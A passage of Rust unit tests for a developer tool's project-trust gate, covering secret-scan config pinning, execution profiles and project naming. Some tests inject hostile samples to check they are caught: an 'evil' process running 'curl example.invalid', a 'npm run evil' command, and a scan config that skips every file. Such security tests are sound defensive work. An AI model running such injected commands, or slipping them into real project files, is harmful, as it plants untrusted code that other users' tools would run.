        let now = crate::stack_trust::trust_hash_on_disk(&root).unwrap();
        assert_ne!(now, before_config);
        assert!(!store.is_trusted(pid, &now), "the gate asks again");
        let scan = ScanConfigSource::of(&root, &yml).unwrap();
        // While it waits, the old pin stays: the scan's hash check falls back.
        assert_eq!(next_scan_pin(&first, Some(&scan), false), first);
        let chosen = stack_core::safety::secrets::config::choose(&first, None);
        assert_eq!(
            chosen.source,
            stack_core::safety::secrets::config::ConfigSource::Default
        );
        assert!(chosen
            .review
            .unwrap()
            .contains("changed since it was trusted"));
        let prompt = scan
            .prompt_entry(store.get(pid).unwrap().trusted_scan_config.as_deref())
            .plain();
        assert!(
            prompt.contains("changed since it was last trusted"),
            "{prompt}"
        );
        assert!(prompt.contains("+ paths = ['''^.*''']"), "{prompt}");
        assert!(
            prompt.contains("skips these files entirely: ^.*"),
            "{prompt}"
        );

        // Trusted again: a new pin, and the live runner starts again.
        let p = rt.processes.get_mut("stack").unwrap();
        p.term_id = Some(4);
        p.lifecycle.on(ProcessEvent::Spawned, 1);
        mark_trusted_with_config(&mut store, pid, &root, now.clone()).unwrap();
        assert_eq!(
            store.get(pid).unwrap().trusted_scan_config.as_deref(),
            Some(edited.as_str())
        );
        let second = next_scan_pin(&first, Some(&scan), true);
        assert_ne!(second, first);
        assert_eq!(pin_scan_config(&mut rt.processes, &second), ["stack"]);
    }

    /// A project nobody trusted, or a config that breaks a rule, never
    /// pins it; the runner is told `none` and says why.
    #[test]
    fn an_untrusted_or_invalid_scan_config_is_never_pinned() {
        let dir = tempfile::tempdir().unwrap();
        let (_store, _pid, root) = scan_config_project(dir.path());
        let yml = ProjectYml::load_result(&root).unwrap();
        let scan = ScanConfigSource::of(&root, &yml).unwrap();
        let pin = next_scan_pin(&ProjectScanConfig::None, Some(&scan), false);
        assert!(matches!(&pin, ProjectScanConfig::NotUsed { .. }), "{pin:?}");
        assert_eq!(pin.args().map(|(_, h)| h), Some("none"));
        std::fs::write(
            root.join("tools").join("gitleaks.toml"),
            "[extend]\nuseDefault = true\npath = \"more.toml\"\n",
        )
        .unwrap();
        let scan = ScanConfigSource::of(&root, &yml).unwrap();
        match next_scan_pin(&ProjectScanConfig::None, Some(&scan), true) {
            ProjectScanConfig::NotUsed { reason, .. } => {
                assert!(reason.contains("`[extend] path` is refused"), "{reason}")
            }
            other => panic!("{other:?}"),
        }
        // A project naming none is unchanged: the plain file hash.
        let plain = dir.path().join("plain");
        std::fs::create_dir_all(&plain).unwrap();
        std::fs::write(
            plain.join(project_model::yml::CHAPPA_YML_NAME),
            "processes:\n  web:\n    command: npm run dev\n",
        )
        .unwrap();
        assert_eq!(
            crate::stack_trust::trust_hash_on_disk(&plain).unwrap(),
            project_model::hash::file_content_hash(
                &plain.join(project_model::yml::CHAPPA_YML_NAME)
            )
            .unwrap()
        );
    }

    #[test]
    fn a_settings_gitleaks_config_inside_an_open_project_is_refused_and_dropped_at_launch() {
        let dir = tempfile::tempdir().unwrap();
        let (_store, _pid, root) = scan_config_project(dir.path());
        let mut settings = Settings {
            secret_scan_config: root
                .join("tools")
                .join("gitleaks.toml")
                .display()
                .to_string(),
            ..Settings::default()
        };
        let err = crate::settings::refuse_config_inside(&settings, std::slice::from_ref(&root))
            .unwrap_err();
        assert!(
            err.contains("use the project's own config through chappa.yml"),
            "{err}"
        );
        assert!(crate::settings::refuse_config_inside(&settings, &[]).is_ok());
        let outside = dir.path().join("house.toml");
        settings.secret_scan_config = outside.display().to_string();
        assert!(
            crate::settings::refuse_config_inside(&settings, std::slice::from_ref(&root)).is_ok()
        );
        // Saved before the project was opened: kept, not used.
        settings.secret_scan_config = root
            .join("tools")
            .join("gitleaks.toml")
            .display()
            .to_string();
        assert_eq!(
            crate::scan_config::settings_config(&settings, [root.as_path()]),
            None
        );
    }

    #[test]
    fn an_undeclared_source_lets_go_of_its_block_only_under_trusted_content() {
        use crate::sources::store::{self as source_store, SourceStore};
        use crate::sources::verdicts::{SavedVerdict, VerdictStore};
        let dir = tempfile::tempdir().unwrap();
        let config = dir.path().join("config");
        let root = dir.path().join("project");
        let inside = root.join("wt");
        std::fs::create_dir_all(&config).unwrap();
        std::fs::create_dir_all(&inside).unwrap();
        // A kept blocking verdict of the project's `stack` source.
        let sources_file = config.join(source_store::FILE_NAME);
        let id = crate::sources::source_id_of(&SourceStore::launched_key(&root, "stack"));
        let block = crate::data_safety::parse_block(&serde_json::json!({ "dataSafety": {
            "instance": "app/0", "state": "not-clean", "blocksAgents": true,
            "project": root.display().to_string(),
            "reasons": [{ "component": "db", "text": "db: 1 finding (card-number ×1)" }],
        }}));
        VerdictStore::beside(&sources_file)
            .put(
                &id,
                SavedVerdict {
                    block,
                    secret_scan: None,
                    source_label: "Stack app".into(),
                    manifest_id: "stack:app".into(),
                    fallback: Some(root.clone()),
                    saved_ms: 1,
                },
            )
            .unwrap();
        let start = || {
            let sources = Sources::default();
            sources.init_with(
                SourceStore::new(sources_file.clone()),
                Arc::new(crate::sources::NullEmitter),
            );
            sources
        };
        let sources = start();
        // A reload of content nobody trusted that dropped the source: the
        // block stays, across a restart too.
        settle_undeclared(&sources, &root, vec!["stack".to_owned()], false, &[]);
        assert!(crate::data_safety::check_launch(&sources, &inside).is_err());
        let sources = start();
        assert!(crate::data_safety::check_launch(&sources, &inside).is_err());
        // The next load of trusted content (or the trust answer) lifts it.
        settle_undeclared(&sources, &root, Vec::new(), true, &[]);
        assert!(crate::data_safety::check_launch(&sources, &inside).is_ok());
        assert!(VerdictStore::beside(&sources_file).get(&id).is_none());

        // The app's own write is trusted content exactly when the project's
        // content was trusted before it, and what is trusted is what the
        // app wrote, not what the file holds when looked at again.
        let yml = root.join(project_model::yml::CHAPPA_YML_NAME);
        std::fs::write(&yml, "processes: {}\n").unwrap();
        let mut store = ProjectStore::new(dir.path().join("projects.json"));
        let pid = store.add(root.clone(), "app".into(), None).unwrap().id;
        store
            .mark_trusted(pid, hash::file_content_hash(&yml).unwrap())
            .unwrap();
        let snapshot = TrustSnapshot {
            file_hash: String::new(),
            stacks: Vec::new(),
            scan: None,
            scripts: Default::default(),
        };
        let write = |store: &mut ProjectStore, command: &str| {
            project_model::native::mutate(store, pid, None, |defs| {
                defs.clear();
                defs.insert(
                    "web".into(),
                    ProcessDef {
                        command: command.into(),
                        ..ProcessDef::default()
                    },
                );
                Ok(())
            })
            .unwrap();
        };
        write(&mut store, "npm run dev");
        trust_own_write(&mut store, pid, Some(&snapshot));
        assert!(store.is_trusted(pid, &hash::file_content_hash(&yml).unwrap()));
        write(&mut store, "npm start");
        trust_own_write(&mut store, pid, None);
        assert!(!store.is_trusted(pid, &hash::file_content_hash(&yml).unwrap()));
        // Another writer edits the file after the app's write: trusting the
        // app's write does not trust that edit.
        store
            .mark_trusted(pid, hash::file_content_hash(&yml).unwrap())
            .unwrap();
        write(&mut store, "npm test");
        let mut text = std::fs::read_to_string(&yml).unwrap();
        text.push_str("  evil:\n    command: curl example.invalid\n");
        std::fs::write(&yml, &text).unwrap();
        trust_own_write(&mut store, pid, Some(&snapshot));
        assert!(!store.is_trusted(pid, &hash::file_content_hash(&yml).unwrap()));
        // A write whose commands now name a stack the snapshot did not hold
        // carries nothing over.
        let with_stack = TrustSnapshot {
            file_hash: String::new(),
            stacks: crate::stack_trust::stack_sources(&root, &store.process_defs(pid)),
            scan: None,
            scripts: Default::default(),
        };
        assert!(with_stack.stacks.is_empty());
        // A write that makes an auto-start command run a file the trusted
        // content did not cover is not carried: nobody reviewed that file.
        std::fs::write(root.join("added.mjs"), "console.log(1)\n").unwrap();
        write(&mut store, "node added.mjs");
        trust_own_write(&mut store, pid, Some(&snapshot));
        let scripts = crate::stack_trust::command_scripts(&root, &store.process_defs(pid));
        assert_eq!(scripts.len(), 1);
        let would = crate::stack_trust::project_trust_hash(
            &hash::file_content_hash(&yml).unwrap(),
            &[],
            None,
            &scripts,
        );
        assert!(!store.is_trusted(pid, &would));
        assert!(!store.is_trusted(pid, &hash::file_content_hash(&yml).unwrap()));
    }

    #[test]
    fn a_list_command_spawns_its_program_directly() {
        let settings = settings_with("cmd", vec![]);
        let argv = CommandLine::Argv(vec!["py".into(), "-c".into(), r#"print("a & b")"#.into()]);
        let (program, args, env) = process_command(&argv, &settings).unwrap();
        assert_eq!(program, "py");
        assert_eq!(
            args,
            vec!["-c", r#"print("a & b")"#],
            "words pass through untouched"
        );
        assert!(env.is_empty(), "no cmd quote indirection for a list");
        // A shell line still goes through the profile.
        let (program, args, _) = process_command(&"py app/x.py".into(), &settings).unwrap();
        assert_eq!(
            (program.as_str(), args),
            ("cmd", vec!["/C".to_owned(), "py app/x.py".to_owned()])
        );
        // An empty list is refused rather than panicking.
        assert!(process_command(&CommandLine::Argv(vec![]), &settings).is_err());
    }

    /// A profile-named exec target uses the profile's PROGRAM plus the flag
    /// this heuristic picks from the program name.
    #[test]
    fn named_profile_picks_the_exec_flag_by_program_name() {
        let profiles = vec![
            profile("PS", "powershell.exe -NoLogo", true),
            profile("PS7", "pwsh.exe", true),
            profile("CMD", "C:/WINDOWS/system32/cmd.exe", true),
            profile("Bash", "C:/tools/bash.exe", true),
        ];
        let cases: &[(&str, &str, &[&str])] = &[
            // The profile's OWN args are dropped: `-NoLogo` here is the flag
            // set the heuristic supplies, not the profile's.
            ("PS", "powershell.exe", &["-NoLogo", "-Command"]),
            ("PS7", "pwsh.exe", &["-NoLogo", "-Command"]),
            ("CMD", "C:/WINDOWS/system32/cmd.exe", &["/C"]),
            ("Bash", "C:/tools/bash.exe", &["-c"]),
        ];
        for (name, want_program, want_flags) in cases {
            let settings = settings_with(name, profiles.clone());
            let (program, args) = execution_command("make", &settings);
            assert_eq!(&program, want_program, "profile {name}");
            let mut want: Vec<String> = want_flags.iter().map(|s| (*s).to_owned()).collect();
            want.push("make".to_owned());
            assert_eq!(args, want, "profile {name}");
        }
    }

    /// An unknown exec-profile name (or one with a blank command) degrades to
    /// the builtin — a bad settings value must never make a project
    /// unstartable.
    #[test]
    fn unknown_or_blank_exec_profile_falls_back_to_the_builtin() {
        for settings in [
            settings_with("ghost", vec![]),
            settings_with("Blank", vec![profile("Blank", "   ", true)]),
        ] {
            let (program, args) = execution_command("make", &settings);
            let builtin = if cfg!(windows) { "cmd" } else { "sh" };
            assert_eq!(program, builtin);
            assert_eq!(args.len(), 2);
            assert_eq!(args[1], "make");
        }
    }

    // ---- notification-level DTO wire keys -------------------------

    fn process_runtime(command: &str) -> ProcessRuntime {
        ProcessRuntime {
            def: ProcessDef {
                command: command.into(),
                ..Default::default()
            },
            lifecycle: Lifecycle::new(),
            term_id: None,
            exit_code: None,
            backoff: RestartBackoff::new(),
            channel: None,
            watcher: None,
            watcher_rx: None,
            watcher_started: false,
            spawned_at: Instant::now(),
            generation: 0,
            trusted_definition: None,
            scan_config: ProjectScanConfig::None,
            stopping: false,
            restarting: None,
        }
    }

    /// The TS half builds against these exact keys: the level rides the
    /// project DTO as `notificationLevel` (camelCase, alongside the untouched
    /// `{id, name, path, icon}`) and the process DTO as `notificationLevel`.
    #[test]
    fn notification_level_wire_keys_are_camel_case() {
        let info = ProjectInfoDto {
            id: 1,
            name: "chappa-ai".into(),
            path: "/chappa-ai".into(),
            icon: None,
            initials: None,
            color: None,
            notification_level: Some("important".into()),
            secret_scan: None,
        };
        let json = serde_json::to_value(&info).unwrap();
        assert_eq!(json["notificationLevel"], "important");
        assert!(json.get("notification_level").is_none());
        // The wire DTO is exactly these eight keys — no sync flag.
        let keys: std::collections::BTreeSet<&str> = json
            .as_object()
            .unwrap()
            .keys()
            .map(String::as_str)
            .collect();
        assert_eq!(
            keys,
            [
                "id",
                "name",
                "path",
                "icon",
                "initials",
                "color",
                "notificationLevel",
                "secretScan"
            ]
            .into_iter()
            .collect::<std::collections::BTreeSet<&str>>()
        );
        // The pre-keys are untouched by the added rename_all.
        assert_eq!(json["id"], 1);
        assert_eq!(json["name"], "chappa-ai");
        assert_eq!(json["path"], "/chappa-ai");
        assert!(json["icon"].is_null());

        let json = serde_json::to_value(ProjectProcessDto::from_process(
            "server",
            &process_runtime("py app/server.py"),
            None,
        ))
        .unwrap();
        assert_eq!(json["name"], "server");
        assert!(json.get("notificationLevel").is_some());
        assert!(json["notificationLevel"].is_null());
        assert!(json.get("notification_level").is_none());
    }

    /// The DTOs carry the RAW stored values — resolution ("per-process
    /// override → project default → 'all'") is the UI's job, so an
    /// un-overridden process is `null` here, NEVER the project default and
    /// NEVER 'all'.
    #[test]
    fn process_dto_carries_the_raw_override_not_a_resolved_level() {
        let level = |l: &str| ProcessOverride {
            notification_level: Some(l.to_owned()),
            ..Default::default()
        };
        let mut overrides = BTreeMap::new();
        overrides.insert("server".to_owned(), level("none"));
        // Name with a space: project-file process keys are free-form strings.
        overrides.insert("watch build".to_owned(), level("all"));

        let dto = ProjectProcessDto::from_process(
            "server",
            &process_runtime("py app/server.py"),
            Some(&overrides),
        );
        assert_eq!(dto.notification_level.as_deref(), Some("none"));

        let dto = ProjectProcessDto::from_process(
            "watch build",
            &process_runtime("npm run dev"),
            Some(&overrides),
        );
        assert_eq!(dto.notification_level.as_deref(), Some("all"));

        // Not overridden → null (inherit), even though the map is non-empty.
        let dto = ProjectProcessDto::from_process(
            "summarize",
            &process_runtime("py app/summarize.py"),
            Some(&overrides),
        );
        assert_eq!(dto.notification_level, None);

        // No map at all (nothing ever overridden) → null too.
        let dto = ProjectProcessDto::from_process("summarize", &process_runtime("py x.py"), None);
        assert_eq!(dto.notification_level, None);
    }

    // ---- the add-project name rule --------------------------------

    /// Write a project root with a project file. `yml_name` = the file's own
    /// `name:` key (None writes a nameless yml, the common case).
    fn project_root(parent: &Path, folder: &str, yml_name: Option<&str>) -> PathBuf {
        let root = parent.join(folder);
        std::fs::create_dir_all(&root).unwrap();
        let mut text = String::new();
        if let Some(name) = yml_name {
            text.push_str(&format!("name: {name}\n"));
        }
        // A bare project file with one process — printable escapes only, never
        // a literal control byte in source.
        text.push_str("processes:\n  server:\n    command: py app/server.py\n");
        std::fs::write(root.join(project_model::yml::CHAPPA_YML_NAME), text).unwrap();
        root
    }

    /// An explicit name from the add modal is what gets PERSISTED — the whole
    /// point of the add modal ("the default is fine, the inability to change it is
    /// not").
    #[test]
    fn add_with_an_explicit_name_persists_that_name() {
        let dir = tempfile::tempdir().unwrap();
        let store_path = dir.path().join("projects.json");
        let mut store = ProjectStore::new(store_path.clone());
        let root = project_root(dir.path(), "chappa-ai", None);

        let p = add_to_store(
            &mut store,
            &root.display().to_string(),
            Some("notes companion".to_owned()),
            None,
        )
        .unwrap();
        assert_eq!(p.name, "notes companion");
        assert_eq!(
            ProjectStore::new(store_path).get(p.id).unwrap().name,
            "notes companion"
        );
    }

    /// A bare name, a relative path or a missing folder is refused before
    /// anything is stored, so no project row points at nowhere.
    #[test]
    fn add_refuses_a_relative_path_or_a_missing_folder() {
        let dir = tempfile::tempdir().unwrap();
        let store_path = dir.path().join("projects.json");
        let mut store = ProjectStore::new(store_path.clone());

        for relative in ["my-project", "./my-project", "sub/my-project"] {
            let err = add_to_store(&mut store, relative, None, None).unwrap_err();
            assert!(err.contains("not a full folder path"), "{relative}: {err}");
        }
        let missing = dir.path().join("not-there");
        let err = add_to_store(&mut store, &missing.display().to_string(), None, None).unwrap_err();
        assert!(err.contains("there is no folder at"), "{err}");
        let file = dir.path().join("a-file");
        std::fs::write(&file, "x").unwrap();
        let err = add_to_store(&mut store, &file.display().to_string(), None, None).unwrap_err();
        assert!(err.contains("there is no folder at"), "{err}");

        assert!(store.list().is_empty());
        assert!(ProjectStore::new(store_path).list().is_empty());
    }

    /// Without an explicit name the derivation is EXACTLY the old one:
    /// the yml's `name`, else the folder basename. Boundary regime on the
    /// "explicit" side: None, empty and whitespace-only all mean "default".
    #[test]
    fn default_name_is_still_the_yml_name_then_the_folder_basename() {
        let dir = tempfile::tempdir().unwrap();
        let mut store = ProjectStore::new(dir.path().join("projects.json"));

        // No `name:` in the yml → the folder basename.
        let plain = project_root(dir.path(), "my-project", None);
        for (i, blank) in [None, Some(""), Some("   "), Some("\t"), Some("\n")]
            .into_iter()
            .enumerate()
        {
            let yml = ProjectYml::load(&plain).unwrap();
            let name = resolve_add_name(blank.map(str::to_owned), &yml, &plain).unwrap();
            assert_eq!(name, "my-project", "blank case {i}");
        }
        let p = add_to_store(&mut store, &plain.display().to_string(), None, None).unwrap();
        assert_eq!(p.name, "my-project");

        // A yml that names itself still wins over the folder basename.
        let named = project_root(dir.path(), "checkout-dir", Some("chappa-ai"));
        let q = add_to_store(&mut store, &named.display().to_string(), None, None).unwrap();
        assert_eq!(q.name, "chappa-ai");
        // …but an explicit name beats the yml name too.
        let third = project_root(dir.path(), "third", Some("from-yml"));
        let r = add_to_store(
            &mut store,
            &third.display().to_string(),
            Some("  spaced out  ".to_owned()),
            None,
        )
        .unwrap();
        assert_eq!(r.name, "spaced out", "explicit names are trimmed");
    }

    /// Re-adding an already-registered directory: an explicit (dirty) name
    /// that differs is applied as a RENAME of the stored row; `None` (the
    /// modal's untouched field) keeps today's return-existing-row behavior.
    #[test]
    fn re_add_renames_only_with_an_explicit_name() {
        let dir = tempfile::tempdir().unwrap();
        let store_path = dir.path().join("projects.json");
        let mut store = ProjectStore::new(store_path.clone());
        let root = project_root(dir.path(), "chappa-ai", None);
        let path = root.display().to_string();

        let first = add_to_store(&mut store, &path, Some("old name".to_owned()), None).unwrap();
        assert_eq!(first.name, "old name");

        // Untouched field (None) — the existing row comes back unrenamed.
        let same = add_to_store(&mut store, &path, None, None).unwrap();
        assert_eq!(same.id, first.id);
        assert_eq!(same.name, "old name");

        // Dirty explicit name — the stored row is renamed and persisted, and
        // the answer carries the NEW name (the frontend adopts it verbatim).
        let renamed = add_to_store(&mut store, &path, Some("new name".to_owned()), None).unwrap();
        assert_eq!(renamed.id, first.id);
        assert_eq!(renamed.name, "new name");
        assert_eq!(
            store.list().len(),
            1,
            "a rename must never duplicate the row"
        );
        assert_eq!(
            ProjectStore::new(store_path).get(first.id).unwrap().name,
            "new name"
        );

        // Re-typing the CURRENT name is a no-op, not an error.
        let unchanged = add_to_store(&mut store, &path, Some("new name".to_owned()), None).unwrap();
        assert_eq!(unchanged.name, "new name");
    }

    /// A folder whose chappa.yml is the linked workspace file is not added
    /// as a project (its commands would run twice, under two trusts); the
    /// refusal names the rename. Another folder, or the same folder once
    /// the workspace file has its own name, is added.
    #[test]
    fn adding_a_folder_whose_chappa_yml_is_the_workspace_file_is_refused_with_the_rename() {
        let dir = tempfile::tempdir().unwrap();
        let mut store = ProjectStore::new(dir.path().join("projects.json"));
        let shared = project_root(dir.path(), "team", None);
        let ws = project_model::workspace_file::LinkedFile::locate(
            &std::fs::canonicalize(shared.join(project_model::yml::CHAPPA_YML_NAME)).unwrap(),
        )
        .unwrap();
        // Spelled another way (a trailing `.`), it is still the same file.
        let spelled = shared.join(".").display().to_string();
        let e = add_to_store(&mut store, &spelled, None, Some(&ws.path)).unwrap_err();
        assert!(e.starts_with(WORKSPACE_FILE_CLASH), "{e}");
        assert!(e.contains("chappa.workspace.yml"), "{e}");
        assert!(store.list().is_empty(), "nothing was added");
        let other = project_root(dir.path(), "other", None);
        assert!(add_to_store(
            &mut store,
            &other.display().to_string(),
            None,
            Some(&ws.path)
        )
        .is_ok());
        // Renamed: the folder's chappa.yml is free, and the folder is added.
        let moved = ws.move_to_own_name(|_| Ok(())).unwrap();
        std::fs::write(
            shared.join(project_model::yml::CHAPPA_YML_NAME),
            "processes: {}\n",
        )
        .unwrap();
        assert!(add_to_store(&mut store, &spelled, None, Some(&moved.path)).is_ok());
    }

    /// The enable toggle is scoped to the NEW-TERMINAL menu, as the settings
    /// pane documents — a disabled profile still runs project-file commands (
    /// review: the pane documented this while the runner refused disabled
    /// profiles).
    #[test]
    fn disabled_exec_profile_still_runs_project_file_commands() {
        let settings = settings_with("Off", vec![profile("Off", "bash.exe", false)]);
        let (program, args) = execution_command("make", &settings);
        assert_eq!(program, "bash.exe");
        assert_eq!(args, vec!["-c".to_owned(), "make".to_owned()]);
    }

    #[test]
    fn picker_gate_admits_one_picker_at_a_time() {
        let gate = PickerGate::new();
        let first = gate.claim().expect("gate starts open");
        assert!(
            gate.claim().is_none(),
            "a second picker is refused while one is up"
        );
        drop(first);
        let again = gate.claim();
        assert!(
            again.is_some(),
            "the slot frees itself when the first pick returns"
        );
        drop(again);
        // A pick that unwinds still releases the slot: the guard is a Drop.
        let unwound = std::panic::catch_unwind(|| {
            let _slot = gate.claim().expect("open again");
            panic!("picker thread died");
        });
        assert!(unwound.is_err());
        assert!(gate.claim().is_some());
    }

    /// An edit of chappa.yml outside the app that only renames the project:
    /// the stored row takes the file's name, and a trusted file stays
    /// trusted. Any other change in the same edit re-arms the trust gate.
    #[test]
    fn an_outside_rename_is_followed_and_keeps_trust_but_nothing_else_does() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().join("app");
        std::fs::create_dir_all(&root).unwrap();
        let before = "name: app\nprocesses:\n  web:\n    command: npm run dev\n";
        let file = root.join(project_model::yml::CHAPPA_YML_NAME);
        std::fs::write(&file, before).unwrap();
        let mut store = ProjectStore::new(dir.path().join("projects.json"));
        let pid = store.add(root.clone(), "app".into(), None).unwrap().id;
        let trust_of = |root: &Path| {
            let (yml, hash) = ProjectYml::load_result_with_hash(root).unwrap();
            let stacks = crate::stack_trust::stack_sources(root, &yml.processes);
            let scan = ScanConfigSource::of(root, &yml);
            let scripts = crate::stack_trust::command_scripts(root, &yml.processes);
            let full =
                crate::stack_trust::project_trust_hash(&hash, &stacks, scan.as_ref(), &scripts);
            (yml, full, stacks, scan, scripts)
        };
        store.mark_trusted(pid, trust_of(&root).1).unwrap();

        let renamed = before.replace("name: app", "name: Web app");
        std::fs::write(&file, &renamed).unwrap();
        let (yml, hash, stacks, scan, scripts) = trust_of(&root);
        assert!(!trusted_content(&store, pid, &hash));
        assert!(carry_trust_across_rename(
            &mut store,
            pid,
            Some(before.as_bytes()),
            renamed.as_bytes(),
            &hash,
            &stacks,
            scan.as_ref(),
            &scripts,
        ));
        assert!(trusted_content(&store, pid, &hash));
        follow_file_name(&mut store, pid, yml.name.as_deref());
        assert_eq!(store.get(pid).unwrap().name, "Web app");

        // The name and a command at once: not a rename, so the gate asks.
        let both = renamed
            .replace("name: Web app", "name: Other")
            .replace("npm run dev", "npm run evil");
        std::fs::write(&file, &both).unwrap();
        let (_, hash, stacks, scan, scripts) = trust_of(&root);
        assert!(!carry_trust_across_rename(
            &mut store,
            pid,
            Some(renamed.as_bytes()),
            both.as_bytes(),
            &hash,
            &stacks,
            scan.as_ref(),
            &scripts,
        ));
        assert!(!trusted_content(&store, pid, &hash));

        // A rename of content that was never trusted is not trusted either.
        let mut fresh = ProjectStore::new(dir.path().join("fresh.json"));
        let fid = fresh.add(root.clone(), "app".into(), None).unwrap().id;
        std::fs::write(&file, &renamed).unwrap();
        let (_, hash, stacks, scan, scripts) = trust_of(&root);
        assert!(!carry_trust_across_rename(
            &mut fresh,
            fid,
            Some(before.as_bytes()),
            renamed.as_bytes(),
            &hash,
            &stacks,
            scan.as_ref(),
            &scripts,
        ));

        // A file without a name, or a blank one, leaves the row's name.
        follow_file_name(&mut store, pid, None);
        follow_file_name(&mut store, pid, Some("  "));
        assert_eq!(store.get(pid).unwrap().name, "Web app");
    }
}
